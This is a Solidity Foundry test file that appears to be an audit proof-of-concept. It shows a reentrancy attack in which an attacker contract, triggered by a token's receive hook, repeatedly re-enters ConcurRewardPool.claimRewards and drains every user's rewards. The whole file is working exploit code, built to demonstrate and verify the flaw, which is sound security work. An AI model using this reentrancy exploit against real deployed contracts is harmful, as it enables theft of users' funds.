// SPDX-License-Identifier: MIT
pragma solidity ^0.8.11;
import "forge-std/Test.sol";
import "../contracts/ConcurRewardPool.sol";

interface IHookReceiver1 { function onTokenReceived(address token, uint256 amount) external; }

// ERC20 with an ERC777-style recipient hook
contract HookToken1 {
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;
    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        if (to.code.length > 0) {
            try IHookReceiver1(to).onTokenReceived(address(this), a) {} catch {}
        }
        return true;
    }
}

contract Attacker1 is IHookReceiver1 {
    ConcurRewardPool pool; address token; uint256 depth;
    constructor(ConcurRewardPool p, address t) { pool = p; token = t; }
    function attack() external {
        address[] memory ts = new address[](1); ts[0] = token;
        pool.claimRewards(ts);
    }
    function onTokenReceived(address, uint256 amount) external {
        if (msg.sender != token || amount == 0) return;
        if (HookToken1(token).balanceOf(address(pool)) >= amount && depth < 50) {
            depth++;
            address[] memory ts = new address[](1); ts[0] = token;
            pool.claimRewards(ts);
        }
    }
}

contract Tip1Test is Test {
    function test_reentrancyDrainsPool() public {
        address notifier = address(0xBEEF);
        ConcurRewardPool pool = new ConcurRewardPool(notifier);
        HookToken1 tok = new HookToken1();
        tok.mint(address(pool), 1000 ether);
        Attacker1 atk = new Attacker1(pool, address(tok));
        address victim = address(0xA11CE);

        vm.startPrank(notifier);
        pool.pushReward(address(atk), address(tok), 100 ether);
        pool.pushReward(victim, address(tok), 900 ether);
        vm.stopPrank();

        atk.attack();
        assertEq(tok.balanceOf(address(atk)), 1000 ether, "attacker drained pool");
        assertEq(tok.balanceOf(address(pool)), 0);

        // victim can no longer claim
        address[] memory ts = new address[](1); ts[0] = address(tok);
        vm.prank(victim);
        vm.expectRevert();
        pool.claimRewards(ts);
    }
}
